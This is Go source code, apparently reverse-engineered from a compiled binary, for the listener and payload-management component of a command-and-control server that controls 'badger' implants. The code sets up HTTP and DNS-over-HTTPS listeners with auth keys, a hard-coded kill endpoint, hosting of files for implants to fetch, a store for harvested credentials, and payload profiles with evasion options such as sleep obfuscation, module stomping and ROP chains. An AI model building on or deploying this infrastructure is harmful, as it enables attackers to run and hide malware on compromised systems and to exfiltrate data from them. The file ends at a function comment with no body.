// brute_listener_api.go - listeners (HTTP/DNS), the badger facing protocol
// handlers, staged payloads and the hosted-file manager.
//
// Recovered from (selection):
//
//	main.returnError (0x718220), main.verify_dns_listener_fields (0x718840),
//	main.br_validate_useragent (0x718f80), main.br_enabled_dns_debug (0x7191c0),
//	main.br_creatednslistener (0x719400), main.verify_http_listener_fields (0x71cfe0),
//	main.br_restartlistener (0x71d640), main.br_createhttplistener (0x71da20),
//	main.parsePivotLoop (0x7219e0), main.parsePivotGraph (0x721cc0),
//	main.Utf8toUtf16 (0x7222e0), main.DecodeUTF16 (0x7223c0),
//	main.get_file_md5 (0x722600), main.parse_badger_entry (0x722820),
//	main.verifyBadgerEntryAuth (0x722fe0), main.extract_badger_post_data (0x723700),
//	main.process_badger_authentication (0x723ba0), main.log_file_upload (0x725ce0),
//	main.process_badger_upload (0x7260a0), main.process_badger_checkin (0x727320),
//	main.(*c2_arghandler).http_request_handler (0x728b80),
//	main.deauth_badger_handler (0x72c480), main.x_forwarded_for_logger (0x72d0e0),
//	main.root_uri_handler (0x72d2e0), main.dns_payload_body_handler (0x72dea0),
//	DNS chunk handlers, main.run_dns_listener (0x732b40), main.run_http_listener
//	(0x733d80), main.br_stoplistener (0x735b20), main.br_listlistener (0x737160),
//	main.br_edit_listener (0x737360), main.br_addlisteneruri (0x737cc0),
//	main.write_download_buffer (0x739420),
//	main.(*c2_arghandler).serve_hosted_file (0x73a3c0), main.br_stophosting
//	(0x73ad00), main.br_listhosted (0x73b540), main.br_listenergraph (0x73b800),
//	main.br_manage_creds (0x73c080), main.br_fetch_creds (0x73c800),
//	main.br_set_payload_config (0x73ca20), main.br_get_fallback_profiles
//	(0x73ce20), main.br_fetch_payload_config (0x73d320), main.convert_shellcode
//	(0x73db40), main.br_stage_builder (0x73dd40), main.br_get_stage (0x73f220),
//	main.br_set_stage (0x73fd40), main.br_delete_payload_config (0x740620),
//	main.br_set_autoruns (0x740a20), main.br_fetch_autoruns (0x741140),
//	main.br_delete_autoruns (0x741360), main.br_payloadgen (0x7417e0),
//	main.br_mark_dead (0x744980), main.br_manage_webhook (0x744d00),
//	main.webhook_connect (0x745700), main.process_badger_output (0x746100),
//	main.rportfwd_recv (0x791800+), main.checkHeaderIp.
package main

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/tls"
	"encoding/base32"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"mime"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode/utf16"

	"github.com/gorilla/websocket"
	"github.com/miekg/dns"
)

// ---------------------------------------------------------------------------
// small helpers
// ---------------------------------------------------------------------------

// returnError sends a JSON status/error map over a websocket.
func returnError(conn *websocket.Conn, task int, statusCode int, errMsg string) {
	_ = statusCode
	_ = errMsg
	write_websocket(conn, map[string]interface{}{
		"access": true,
		"status": false,
		"task":   task,
	})
}

// returnHTTPError answers an HTTP request with the fixed JSON error body the
// original uses for unknown hosted files (main.returnError, 0x718220).
func returnHTTPError(w http.ResponseWriter) {
	body, _ := json.Marshal(map[string]interface{}{
		"statusCode": 404,
		"error":      "Not Found",
	})
	w.Header().Set("Content-Type", "application/json")
	if _, err := w.Write(body); err != nil {
		go verbosity_logger(fmt.Sprintf("Websocket error: %s", err))
	}
}

// Utf8toUtf16 converts a UTF-8 string into a UTF-16LE byte slice.
func Utf8toUtf16(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, len(u)*2)
	for i, v := range u {
		binary.LittleEndian.PutUint16(out[i*2:], v)
	}
	return out
}

// DecodeUTF16 decodes a UTF-16LE byte slice into a string.
func DecodeUTF16(b []byte) (string, error) {
	if len(b)%2 != 0 {
		return "", fmt.Errorf("invalid length/byte array")
	}
	u := make([]uint16, len(b)/2)
	for i := range u {
		u[i] = binary.LittleEndian.Uint16(b[i*2:])
	}
	return string(utf16.Decode(u)), nil
}

// get_file_md5 returns the MD5 of a file (nil when it cannot be opened).
func get_file_md5(path string) []byte {
	f, err := os.Open(path)
	if err != nil {
		return nil
	}
	defer f.Close()
	h := md5.New()
	if _, err := io.Copy(h, f); err != nil {
		return nil
	}
	return h.Sum(nil)
}

// checkHeaderIp returns the real client IP honouring the usual proxy headers.
func checkHeaderIp(r *http.Request) string {
	if v := r.Header.Get("X-FORWARDED-FOR"); v != "" {
		return strings.Split(v, ",")[0]
	}
	if v := r.Header.Get("CF-CONNECTING-IP"); v != "" {
		return v
	}
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return r.RemoteAddr
	}
	return host
}

// x_forwarded_for_logger writes the X-FORWARDED-FOR header of a request into
// the badger log.
func x_forwarded_for_logger(r *http.Request, uid string) {
	if v := r.Header.Get("X-FORWARDED-FOR"); v != "" {
		badger_logger(uid, fmt.Sprintf("[+] %s (%s): %s\n", r.RemoteAddr, uid, v), false)
		badger_logger(uid, "------------------------------------------------------------", false)
	}
}

// sprintf is a tiny indirection so the reconstruction reads like the original
// call sites (fmt.Sprintf).
func sprintf(format string, args ...interface{}) string { return fmt.Sprintf(format, args...) }

// nowAdd returns now + d.
func nowAdd(d time.Duration) time.Time { return time.Now().Add(d) }

// ---------------------------------------------------------------------------
// listener field validation
// ---------------------------------------------------------------------------

// verify_dns_listener_fields checks the mandatory fields of a DOH listener.
func verify_dns_listener_fields(msg map[string]interface{}) error {
	inner, ok := msg["listener"].(map[string]interface{})
	if !ok {
		return fmt.Errorf("missing field: listener")
	}
	msg = inner
	required := []string{"host", "port", "ssl", "os_type", "die_offline", "c2_uri",
		"listener_name", "is_random", "c2_authkeys", "auth_count", "auth_type"}
	for _, k := range required {
		if _, ok := msg[k]; !ok {
			return fmt.Errorf("missing field: %s", k)
		}
	}
	name, ok := msg["listener_name"].(string)
	if !ok {
		return fmt.Errorf("invalid field: listener_name")
	}
	port, ok := msg["port"].(string)
	if !ok {
		return fmt.Errorf("invalid field: port")
	}
	stateMutex.Lock()
	if _, exists := listeners[name]; exists {
		stateMutex.Unlock()
		return fmt.Errorf("duplicate listener name: %s", name)
	}
	for _, info := range listeners {
		if p, ok := info["port"].(string); ok && p == port {
			stateMutex.Unlock()
			return fmt.Errorf("duplicate listener port: %s", port)
		}
	}
	stateMutex.Unlock()
	for _, k := range []string{"dns_interval", "dnshost", "spoofTxt", "checkinA", "idleA",
		"rotational_host", "useragent", "obfsleep"} {
		if _, ok := msg[k]; !ok {
			return fmt.Errorf("missing field: %s", k)
		}
	}
	return nil
}

// verify_http_listener_fields checks the mandatory fields of an HTTP listener.
func verify_http_listener_fields(msg map[string]interface{}) error {
	inner, ok := msg["listener"].(map[string]interface{})
	if !ok {
		return fmt.Errorf("missing field: listener")
	}
	msg = inner
	required := []string{"host", "port", "os_type", "die_offline", "ssl", "c2_uri",
		"listener_name", "is_random", "c2_authkeys", "auth_count", "auth_type",
		"rotational_host", "useragent", "obfsleep", "data_encoding"}
	for _, k := range required {
		if _, ok := msg[k]; !ok {
			return fmt.Errorf("missing field: %s", k)
		}
	}
	name, ok := msg["listener_name"].(string)
	if !ok {
		return fmt.Errorf("invalid field: listener_name")
	}
	port, ok := msg["port"].(string)
	if !ok {
		return fmt.Errorf("invalid field: port")
	}
	stateMutex.Lock()
	if _, exists := listeners[name]; exists {
		stateMutex.Unlock()
		return fmt.Errorf("duplicate listener name: %s", name)
	}
	for _, info := range listeners {
		if p, ok := info["port"].(string); ok && p == port {
			stateMutex.Unlock()
			return fmt.Errorf("duplicate listener port: %s", port)
		}
	}
	stateMutex.Unlock()
	return nil
}

// br_validate_useragent toggles User-Agent validation for listeners.
func br_validate_useragent(conn *websocket.Conn) {
	validateUA = !validateUA
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 63, "enabled": validateUA,
	})
	if validateUA {
		verbosity_logger("User-Agent validation for listeners enabled")
	} else {
		verbosity_logger("User-Agent validation for listeners disabled")
	}
}

// br_enabled_dns_debug toggles DNS debug logging.
func br_enabled_dns_debug(conn *websocket.Conn) {
	dnsDebug = !dnsDebug
	if dnsDebug {
		verbosity_logger("DNS debug logs enabled")
	} else {
		verbosity_logger("DNS debug logs disabled")
	}
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 49, "debug": dnsDebug,
	})
}

// ---------------------------------------------------------------------------
// listener creation / management
// ---------------------------------------------------------------------------

// newListenerInfo snapshots the listener profile fields shared by HTTP/DNS.
func newListenerInfo(msg map[string]interface{}) map[string]interface{} {
	keys := []string{"host", "port", "obfsleep", "sleep", "jitter", "delay_exec", "dns_interval",
		"os_type", "spoofTxt", "dnshost", "checkinA", "idleA", "rotational_host", "useragent",
		"c2_uri", "c2_authkeys", "die_offline", "is_random", "auth_type", "auth_count", "type",
		"proxy", "proxy_user", "proxy_pass", "stomp", "exec_method", "entrypoint",
		"entrypoint_offset", "rop_dll", "stack_chain", "fallback", "fallback_counter", "killdate",
		"key_strategy_type", "key_strategy_value", "data_encoding", "mutate_data_method",
		"mutate_data_file", "prepend", "append", "prepend_response", "append_response",
		"empty_response", "response_headers"}
	info := map[string]interface{}{}
	for _, k := range keys {
		if v, ok := msg[k]; ok {
			info[k] = v
		}
	}
	// Listener URIs (per host/port) get a random path.
	count := numOf(msg["auth_count"])
	if count == 0 {
		count = 1
	}
	uris := make([]string, count)
	for i := range uris {
		uris[i] = GenNonce()[:16]
	}
	info["c2_uri_list"] = uris
	return info
}

// br_createhttplistener registers and starts an HTTP(S) listener.
func firstAuthKey(info map[string]interface{}) string {
	switch keys := info["c2_authkeys"].(type) {
	case []string:
		if len(keys) > 0 {
			return keys[0]
		}
	case []interface{}:
		if len(keys) > 0 {
			return fmt.Sprint(keys[0])
		}
	}
	return ""
}

func buildHTTPPayloadConfig(info map[string]interface{}) map[string]interface{} {
	cfg := map[string]interface{}{
		"type":          "HTTP",
		"host":          "NA",
		"port":          info["port"],
		"sleep":         info["sleep"],
		"jitter":        info["jitter"],
		"delay_exec":    info["delay_exec"],
		"die_offline":   info["die_offline"],
		"ssl":           info["ssl"],
		"useragent":     info["useragent"],
		"obfsleep":      info["obfsleep"],
		"data_encoding": info["data_encoding"],
		"c2_uri":        info["c2_uri"],
		"c2_auth":       firstAuthKey(info),
	}
	for _, k := range []string{"request_headers", "proxy", "proxy_user", "proxy_pass", "prepend", "append", "prepend_response", "append_response", "empty_response", "response_headers"} {
		if v, ok := info[k]; ok {
			cfg[k] = v
		}
	}
	return cfg
}

func buildDNSPayloadConfig(info map[string]interface{}) map[string]interface{} {
	cfg := map[string]interface{}{
		"type":         "DOH",
		"host":         "NA",
		"port":         "443",
		"sleep":        info["sleep"],
		"jitter":       info["jitter"],
		"delay_exec":   info["delay_exec"],
		"die_offline":  info["die_offline"],
		"ssl":          info["ssl"],
		"useragent":    info["useragent"],
		"obfsleep":     info["obfsleep"],
		"c2_uri":       info["c2_uri"],
		"c2_auth":      firstAuthKey(info),
		"dnshost":      info["dnshost"],
		"checkinA":     info["checkinA"],
		"idleA":        info["idleA"],
		"spoofTxt":     info["spoofTxt"],
		"dns_interval": info["dns_interval"],
	}
	for _, k := range []string{"request_headers", "proxy", "proxy_user", "proxy_pass", "fallback", "fallback_counter", "key_strategy_type", "key_strategy_value", "exec_method", "entrypoint", "entrypoint_offset", "rop_dll", "stack_chain", "killdate"} {
		if v, ok := info[k]; ok {
			cfg[k] = v
		}
	}
	return cfg
}

func normalizeListenerAuthKeys(info map[string]interface{}, inner map[string]interface{}) {
	keys := []string{}
	for _, v := range interface2slice(inner["c2_authkeys"]) {
		keys = append(keys, fmt.Sprint(v))
	}
	authType, _ := info["auth_type"].(bool)
	isRandom, _ := info["is_random"].(bool)
	switch {
	case authType && isRandom:
		n := numOf(inner["auth_count"])
		if n < 1 {
			n = 1
		}
		out := make([]string, 0, n)
		for i := 0; i < n; i++ {
			out = append(out, GenNonce()[:16])
		}
		info["c2_authkeys"] = out
		info["auth_count"] = n
	case authType:
		info["c2_authkeys"] = keys
		info["auth_count"] = len(keys)
	case isRandom:
		info["c2_authkeys"] = []string{GenNonce()[:16]}
		info["auth_count"] = 1
	default:
		first := ""
		if len(keys) > 0 {
			first = keys[0]
		}
		info["c2_authkeys"] = []string{first}
		info["auth_count"] = 1
	}
}

func br_createhttplistener(user string, conn *websocket.Conn, msg map[string]interface{}) {
	if err := verify_http_listener_fields(msg); err != nil {
		returnError(conn, 6, 400, err.Error())
		return
	}
	inner, _ := msg["listener"].(map[string]interface{})
	name, _ := inner["listener_name"].(string)

	// The original rebuilds a fixed 22-field listener record; anything else in
	// the request (listener_name, bgr, type, uri, dnshost-lntdll, unknown keys)
	// is dropped.
	info := map[string]interface{}{}
	for _, k := range []string{"host", "port", "os_type", "c2_uri", "c2_authkeys",
		"auth_count", "auth_type", "rotational_host", "useragent", "obfsleep",
		"data_encoding", "die_offline", "is_random", "ssl", "prepend", "append",
		"prepend_response", "append_response", "empty_response"} {
		if v, ok := inner[k]; ok {
			info[k] = v
		}
	}
	for _, d := range []struct {
		key string
		def int
	}{{"sleep", 60}, {"jitter", 40}, {"delay_exec", 200}} {
		val := d.def
		if f, ok := inner[d.key].(float64); ok {
			val = int(f)
		}
		info[d.key] = val
	}
	normalizeListenerAuthKeys(info, inner)

	cfg := buildHTTPPayloadConfig(info)
	stateMutex.Lock()
	listeners[name] = info
	// Creating a listener also registers its payload profile under the listener name.
	payloadConfigs[name] = cfg
	stateMutex.Unlock()

	verbosity_logger(fmt.Sprintf("Listener started by %s => %s:%s", user, fmt.Sprint(info["host"]), fmt.Sprint(info["port"])))
	run_http_listener(name, info)
	broadcast_listeners()
}

// br_creatednslistener registers and starts a DoH listener.
func br_creatednslistener(user string, conn *websocket.Conn, msg map[string]interface{}) {
	if err := verify_dns_listener_fields(msg); err != nil {
		returnError(conn, 48, 400, err.Error())
		return
	}
	inner, _ := msg["listener"].(map[string]interface{})
	name, _ := inner["listener_name"].(string)
	info := map[string]interface{}{}
	for _, k := range []string{"host", "port", "os_type", "ssl", "c2_uri", "is_random",
		"auth_type", "rotational_host", "dnshost", "idleA", "checkinA", "spoofTxt",
		"useragent", "die_offline", "obfsleep", "c2_authkeys", "auth_count"} {
		if v, ok := inner[k]; ok {
			info[k] = v
		}
	}
	defaults := []struct {
		key string
		def int
	}{{"sleep", 60}, {"jitter", 40}, {"delay_exec", 200}, {"dns_interval", 100}}
	for _, d := range defaults {
		val := d.def
		if f, ok := inner[d.key].(float64); ok {
			val = int(f)
		}
		info[d.key] = val
	}
	for _, k := range []string{"proxy", "proxy_user", "proxy_pass", "stomp", "exec_method",
		"entrypoint", "entrypoint_offset", "rop_dll", "stack_chain", "fallback",
		"fallback_counter", "killdate", "key_strategy_type", "key_strategy_value",
		"request_headers"} {
		if v, ok := inner[k]; ok {
			info[k] = v
		}
	}
	normalizeListenerAuthKeys(info, inner)

	cfg := buildDNSPayloadConfig(info)
	stateMutex.Lock()
	listeners[name] = info
	payloadConfigs[name] = cfg
	stateMutex.Unlock()

	verbosity_logger(fmt.Sprintf("Listener started by %s => %s:%s", user, fmt.Sprint(info["host"]), fmt.Sprint(info["port"])))
	go run_dns_listener(name, info)
	broadcast_listeners()
}

// br_restartlistener stops and starts a listener again.  The request embeds
// the complete listener record under "listener", with "listener_name" inside
// that map; the original stops the existing listener first and then calls
// br_creatednslistener when type=="doh", otherwise br_createhttplistener.
func br_restartlistener(user, token string, conn *websocket.Conn, msg map[string]interface{}) {
	resp := map[string]interface{}{"access": true, "status": false, "task": 53}

	inner, ok := msg["listener"].(map[string]interface{})
	if !ok {
		write_websocket(conn, resp)
		return
	}
	name, ok := inner["listener_name"].(string)
	if !ok {
		write_websocket(conn, resp)
		return
	}

	stopMsg := map[string]interface{}{"task": 7, "listener": name}
	br_stoplistener(user, token, conn, stopMsg)

	if kind, ok := msg["type"].(string); ok {
		if kind == "doh" {
			br_creatednslistener(user, conn, msg)
		} else {
			br_createhttplistener(user, conn, msg)
		}
	}

	write_websocket(conn, resp)
}

// br_stoplistener stops a listener.  The original does not tear the server
// down directly: it sends a kill request to the listener's own control
// endpoint (HTTP POST /c0d817... or a specially crafted DNS A query for DoH),
// waits for the acknowledgement, and only then removes the listener state.
func br_stoplistener(user, token string, conn *websocket.Conn, msg map[string]interface{}) {
	task := numOf(msg["task"])
	if task == 0 {
		task = 7
	}
	initialResp := map[string]interface{}{"access": true, "status": false, "task": task}

	name, ok := msg["listener"].(string)
	if !ok {
		write_websocket(conn, initialResp)
		return
	}

	stateMutex.Lock()
	info, exists := listeners[name]
	if !exists || info == nil {
		stateMutex.Unlock()
		write_websocket(conn, initialResp)
		return
	}
	host, _ := info["host"].(string)
	port, _ := info["port"].(string)
	_, isDNS := info["dnshost"].(string)
	stateMutex.Unlock()

	cleanup := func() {
		stateMutex.Lock()
		delete(listeners, name)
		delete(payloadConfigs, name)
		delete(listenerCancels, name)
		delete(listenerMux, name)
		stateMutex.Unlock()
	}

	if isDNS {
		stateMutex.Lock()
		info = listeners[name]
		dnshost, _ := info["dnshost"].(string)
		idleA, _ := info["idleA"].(string)
		stateMutex.Unlock()

		hosts := strings.Split(dnshost, ",")
		firstHost := ""
		if len(hosts) > 0 {
			firstHost = hosts[0]
		}
		resolver := &net.Resolver{PreferGo: true}
		resolver.Dial = func(ctx context.Context, network, address string) (net.Conn, error) {
			if network == "" {
				network = "udp"
			}
			return (&net.Dialer{}).DialContext(ctx, network, host+":"+port)
		}
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		addrs, err := resolver.LookupHost(ctx, "c0d817e3675adf34f1839e58e46ecb63."+firstHost)
		cancel()
		if err != nil {
			write_websocket(conn, map[string]interface{}{
				"access": true, "status": false, "listener": name, "task": task,
			})
			return
		}
		if len(addrs) == 0 || addrs[0] != idleA {
			write_websocket(conn, initialResp)
			return
		}
		cleanup()
		time.Sleep(time.Second)
		broadcast_listeners()
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": true, "listener": name, "task": task,
		})
		return
	}

	// HTTP/HTTPS listener: authenticate to the listener's kill endpoint and
	// ask it to shut down.  The request carries the operator user/token.
	reqMap := map[string]interface{}{}
	for k, v := range msg {
		reqMap[k] = v
	}
	reqMap["user"] = user
	reqMap["token"] = token
	body, _ := json.Marshal(reqMap)

	scheme := "http://"
	if secure, _ := info["ssl"].(bool); secure {
		scheme = "https://"
	}
	url := scheme + host + ":" + port + "/c0d817e3675adf34f1839e58e46ecb63"
	client := &http.Client{Transport: &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
	}}
	resp, err := client.Post(url, "application/json", bytes.NewBuffer(body))
	if err != nil {
		write_websocket(conn, initialResp)
		return
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(resp.Body)
	if err != nil {
		write_websocket(conn, initialResp)
		return
	}
	var result map[string]interface{}
	if err := json.Unmarshal(data, &result); err != nil {
		return
	}
	access, _ := result["access"].(bool)
	status, _ := result["status"].(bool)
	if !access || !status {
		write_websocket(conn, initialResp)
		return
	}
	time.Sleep(time.Second)
	cleanup()
	broadcast_listeners()
	write_websocket(conn, map[string]interface{}{
		"listener": name, "access": true, "status": true, "task": task,
	})
}

// listenersMap renders the listener table as a name -> record map.
func listenersMap() map[string]interface{} {
	out := map[string]interface{}{}
	stateMutex.Lock()
	for name, l := range listeners {
		e := map[string]interface{}{}
		for k, v := range l {
			e[k] = v
		}
		out[name] = e
	}
	stateMutex.Unlock()
	return out
}

// br_listlistener lists all listeners.
func br_listlistener(conn *websocket.Conn) {
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 8, "listeners": listenersMap(),
	})
}

// br_edit_listener returns the profile of a listener for editing.
func br_edit_listener(conn *websocket.Conn, msg map[string]interface{}) {
	name, _ := msg["listener"].(string)
	stateMutex.Lock()
	info := listeners[name]
	stateMutex.Unlock()

	if info == nil {
		names := []string{}
		stateMutex.Lock()
		for pname := range payloadConfigs {
			names = append(names, pname)
		}
		stateMutex.Unlock()
		sort.Strings(names)
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": false, "task": 28, "profile_list": names,
		})
		return
	}
	names := []string{}
	stateMutex.Lock()
	for pname := range payloadConfigs {
		names = append(names, pname)
	}
	stateMutex.Unlock()
	sort.Strings(names)

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 28,
		"listener_name": name, "listener": info, "type": info["type"],
		"profile_list": names,
	})
}

// verify_listener_uri checks the nested listener_uri record and whether the
// listener it names exists (main.verify_listener_uri, 0x7377e0).
func verify_listener_uri(msg map[string]interface{}) bool {
	raw, ok := msg["listener_uri"]
	if !ok || raw == nil {
		return false
	}
	inner, ok := raw.(map[string]interface{})
	if !ok || inner == nil {
		return false
	}
	for _, k := range []string{"listener_name", "uri", "mime_type"} {
		v, ok := inner[k]
		if !ok || v == nil {
			return false
		}
	}
	name, _ := inner["listener_name"].(string)

	stateMutex.Lock()
	_, exists := listeners[name]
	stateMutex.Unlock()
	return exists
}

// br_addlisteneruri hosts a base64 file under a listener URI.  The record is
// kept in hostedFiles keyed by "<listener>/<uri>"; the file itself is written
// to hosted/<last URI segment> (main.br_addlisteneruri, 0x737cc0).
func br_addlisteneruri(user string, conn *websocket.Conn, msg map[string]interface{}) {
	ack := map[string]interface{}{"access": true, "status": false, "task": 9}

	if !verify_listener_uri(msg) {
		write_websocket(conn, ack)
		return
	}
	inner, _ := msg["listener_uri"].(map[string]interface{})
	name, _ := inner["listener_name"].(string)
	uri, _ := inner["uri"].(string)
	mimeType, _ := inner["mime_type"].(string)

	stateMutex.Lock()
	info := listeners[name]
	_, isDNS := info["dnshost"]
	stateMutex.Unlock()
	if isDNS {
		go verbosity_logger("Cannot host files on a DNS server")
		write_websocket(conn, ack)
		return
	}

	stateMutex.Lock()
	host := fmt.Sprint(info["host"])
	port := fmt.Sprint(info["port"])
	secure, _ := info["ssl"].(bool)
	stateMutex.Unlock()

	scheme := "http://"
	if secure {
		scheme = "https://"
	}
	thisC2 := scheme + host + ":" + port

	stateMutex.Lock()

	// Re-adding an existing C2 URI is a silent no-op.
	if uris, ok := info["c2_uri"].([]interface{}); ok {
		for _, u := range uris {
			if us, ok := u.(string); ok && us == uri {
				stateMutex.Unlock()
				write_websocket(conn, ack)
				return
			}
		}
	}

	key := name + uri
	if len(uri) > 0 && uri[0] != '/' {
		key = name + "/" + uri
	}

	replace := false
	if _, ok := hostedFiles[key]; ok {
		if _, has := inner["buffer"]; !has {
			stateMutex.Unlock()
			write_websocket(conn, ack)
			return
		}
		replace = true
	} else if _, ok := hostedRemoved[key]; ok {
		if _, has := inner["buffer"]; !has {
			stateMutex.Unlock()
			write_websocket(conn, ack)
			return
		}
		replace = true
	}

	rawBuf, hasBuf := inner["buffer"]
	if !hasBuf {
		go verbosity_logger("Error writing file. File was 0 bytes")
		stateMutex.Unlock()
		write_websocket(conn, ack)
		return
	}
	buffer, _ := rawBuf.(string)

	uri = "/" + uri
	parts := strings.Split(uri, "/")
	fname := parts[len(parts)-1]
	path := "hosted/" + fname

	f, err := os.OpenFile(path, os.O_RDWR|os.O_CREATE, 0777)
	if err != nil {
		go verbosity_logger(fmt.Sprintf("Error writing file %s: %v", path, err))
		stateMutex.Unlock()
		write_websocket(conn, ack)
		return
	}

	data, derr := base64.StdEncoding.DecodeString(buffer)
	if derr != nil {
		go verbosity_logger(fmt.Sprintf("Error parsing response: %s", buffer))
		stateMutex.Unlock()
		f.Close()
		write_websocket(conn, ack)
		return
	}
	if _, werr := f.Write(data); werr != nil {
		go verbosity_logger(fmt.Sprintf("Error writing file %s: %v", path, werr))
		stateMutex.Unlock()
		f.Close()
		write_websocket(conn, ack)
		return
	}

	hostedFiles[key] = mimeType
	if replace {
		delete(hostedRemoved, key)
	} else if mux := listenerMux[name]; mux != nil {
		h := &c2_arghandler{this_c2: "http://" + host + ":" + port, this_c2_id: name}
		mux.Handle(uri, http.HandlerFunc(h.serve_hosted_file))
	}

	stateMutex.Unlock()

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 9,
	})
	go verbosity_logger(fmt.Sprintf("Listener URI added: %s%s by %s", thisC2, uri, user))
	go broadcast_listeners()
	f.Close()
}

// br_stophosting removes a hosted file (main.br_stophosting, 0x73ad00).
func br_stophosting(user string, conn *websocket.Conn, msg map[string]interface{}) {
	ack := map[string]interface{}{"access": true, "status": true, "task": 10}

	raw, ok := msg["hosted"]
	if !ok {
		write_websocket(conn, ack)
		return
	}
	key, ok := raw.(string)
	if !ok {
		write_websocket(conn, ack)
		return
	}

	// The key is "<listener>/<uri>"; the second segment names the file.
	parts := strings.Split(key, "/")
	if len(parts) <= 1 {
		panic("runtime error: index out of range [1] with length 1")
	}
	fname := parts[1]

	if err := os.Remove("hosted/" + fname); err != nil {
		go verbosity_logger(fmt.Sprintf("Error removing file: %s => %s", fname, err.Error()))
	}

	stateMutex.Lock()
	hostedRemoved[key] = hostedFiles[key]
	delete(hostedFiles, key)
	snapshot := map[string]string{}
	for k, v := range hostedFiles {
		snapshot[k] = v
	}
	stateMutex.Unlock()

	go verbosity_logger(fmt.Sprintf("Removed hosted file: %s => %s", key, user))

	ack["hosted"] = snapshot
	write_websocket(conn, ack)
}

// br_listhosted returns the hosted-file table (main.br_listhosted, 0x73b540).
func br_listhosted(conn *websocket.Conn) {
	stateMutex.Lock()
	snapshot := map[string]string{}
	for k, v := range hostedFiles {
		snapshot[k] = v
	}
	stateMutex.Unlock()

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 11, "hosted": snapshot,
	})
}

// br_listenergraph builds the pivot/listener graph for the UI.
func br_listenergraph(conn *websocket.Conn, msg map[string]interface{}) {
	// Without a listener argument the original only acknowledges the task.
	if _, ok := msg["listener"].(string); !ok {
		write_websocket(conn, map[string]interface{}{
			"access": true, "status": true, "task": 12,
		})
		return
	}
	// A string listener name must exist, otherwise the original answers false.
	if name, ok := msg["listener"].(string); ok && name != "" {
		stateMutex.Lock()
		_, exists := listeners[name]
		stateMutex.Unlock()
		if !exists {
			write_websocket(conn, map[string]interface{}{
				"access": true, "status": false, "task": 12,
			})
			return
		}
	}
	children := []interface{}{}
	stateMutex.Lock()
	for name := range listeners {
		children = append(children, map[string]interface{}{"name": name})
	}
	meta := []interface{}{}
	for uid, b := range badgers {
		meta = append(meta, map[string]interface{}{"name": uid, "b_h_name": b["b_h_name"], "b_l_ip": b["b_l_ip"]})
	}
	stateMutex.Unlock()

	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 12,
		"listener":   "listeners",
		"path":       "listener",
		"name":       "listener",
		"children":   children,
		"graphs":     children,
		"graph_meta": meta,
	})
}

// ---------------------------------------------------------------------------
// credentials / payload configuration / autoruns / stages
// ---------------------------------------------------------------------------

// br_manage_creds adds or deletes credentials.
func br_manage_creds(conn *websocket.Conn, msg map[string]interface{}) {
	added := false
	if v, ok := msg["add_creds"]; ok {
		batch := interface2slice(v)
		stateMutex.Lock()
		// Credentials are kept per batch: the UI shows one row per add.
		credentials = append(credentials, batch)
		creds := credentials
		stateMutex.Unlock()
		added = true

		write_websocket(conn, map[string]interface{}{
			"access": true, "status": true, "task": 14,
		})
		broadcast_handler(map[string]interface{}{
			"access": true, "status": true, "task": 24,
			"credentials": creds,
		})
		go verbosity_logger("New credentials added")
	}
	if v, ok := msg["del_creds"]; ok {
		del := map[string]bool{}
		for _, c := range interface2slice(v) {
			del[jsonValue(c)] = true
		}
		stateMutex.Lock()
		kept := []interface{}{}
		for _, batch := range credentials {
			if del[jsonValue(batch)] {
				continue
			}
			if list, ok := batch.([]interface{}); ok {
				filtered := []interface{}{}
				for _, c := range list {
					if !del[jsonValue(c)] {
						filtered = append(filtered, c)
					}
				}
				if len(filtered) != 0 {
					kept = append(kept, filtered)
				}
				continue
			}
			kept = append(kept, batch)
		}
		credentials = kept
		stateMutex.Unlock()
	}

	if added {
		return
	}
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 14,
	})
}

// br_fetch_creds returns the credential table.
func br_fetch_creds(conn *websocket.Conn) {
	write_websocket(conn, map[string]interface{}{
		"access": true, "status": true, "task": 15, "credentials": nilIfEmpty(credentials),
	})
}

// br_set_payload_config stores a payload profile.
func br_set_payload_config(conn *websocket.Conn, msg map[string]interface{}) {
	merged := false
	if cfgs, ok := msg["payload_config"].(map[string]interface{}); ok {
		stateMutex.Lock()
		for name, v := range cfgs {
			if m, ok := v.(map[string]interface{}); ok {
				payloadConfigs[name] = m
				merged = true
			}
		}
		stateMutex.Unlock()
	}
	resp := map[string]interface{}{"access": true, "status": merged, "task": 30}
	if _, ok := msg["payload_config"]; ok {
		resp["payload_config"] = payloadConfigs
	}
	if show, ok := msg["show"].(map[string]interface{}); ok {
		resp["show"] = show
	}
	write_websocket(conn, resp)
}

// br_get_fallback_profiles returns the loader profiles for a transport type.
func br_get_fallback_profiles(conn *websocket.Conn, msg map[string]interface{}) {
	kind, _ := msg["type"].(string)
	stateMutex.Lock()
	names := make([]string, 0, len(payloadConfigs))
	for name, entry := range payloadConfigs {
		// The original only lists fallback-capable profiles: the entry's own
		// "type" must be HTTP or DOH. Configs without a type are ignored even
		// though they are stored.
		cfgType, ok := entry["type"].(string)
		if !ok || (cfgType != "HTTP" && cfgType != "DOH") {
			continue
		}
		names = append(names, name)
	}
	stateMutex.Unlock()
	sort.Strings(names)
	list := []interface{}{}
	for _, name := range names {
		list = append(list, name)
	}
	resp := map[string]interface{}{
		"access": true, "status": true, "task": 61,
		"profile_list": list,
	}
	if _, ok := msg["type"]; ok {
		resp["type"] = kind
	}
	write_websocket(conn, resp)
}

// br_fetch_payload_config returns the payload configuration profiles.
